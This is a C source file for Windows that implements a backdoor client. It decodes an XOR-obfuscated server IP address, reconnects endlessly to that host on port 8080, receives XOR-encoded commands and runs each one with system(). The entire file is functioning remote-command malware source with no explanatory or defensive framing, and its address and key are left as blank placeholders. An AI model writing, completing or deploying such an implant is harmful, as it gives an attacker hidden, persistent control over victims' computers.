#include <winsock2.h>
#include <ws2tcpip.h>
#include <stdio.h>
#include <string.h>
#include "function.c"
#include <stdlib.h>


#define IP_CRYPT ""
#define PORT 8080
#define MASK ""

int main(int argc, char const* argv[])
{
    WSADATA wsaData;
    SOCKET client_fd;
    struct sockaddr_in serv_addr = {};
    char cmd[512] = {};
    char ip[16] = {};
    strncpy(ip, IP_CRYPT, sizeof(IP_CRYPT));
    xor_string(ip, MASK, strlen(ip));
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        printf("WSAStartup error: %d\n", WSAGetLastError());
        return 1;
    }



    serv_addr.sin_family = AF_INET;
    serv_addr.sin_port = htons(PORT);

    if (InetPtonA(AF_INET, ip, &serv_addr.sin_addr) != 1) {
        printf("Invalid IP address\n");
        closesocket(client_fd);
        WSACleanup();
        return 1;
    }

    for(;;){
        if ((client_fd = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP)) == INVALID_SOCKET) 
            continue;

            
        if (connect(client_fd, (struct sockaddr*)&serv_addr, sizeof(serv_addr)) == SOCKET_ERROR) {

            closesocket(client_fd);
            continue;
        }
            
        for(;;){
            memset(cmd, 0, sizeof(cmd));
            ssize_t bytes = recv(client_fd, cmd, sizeof(cmd)-1, 0);
            if(bytes > 0){
                xor_string(cmd, MASK, strlen(cmd));
                system(cmd);
            }
            else {
                closesocket(client_fd);
                break;
            }
        }
    }
    
  
    
    return 0;
}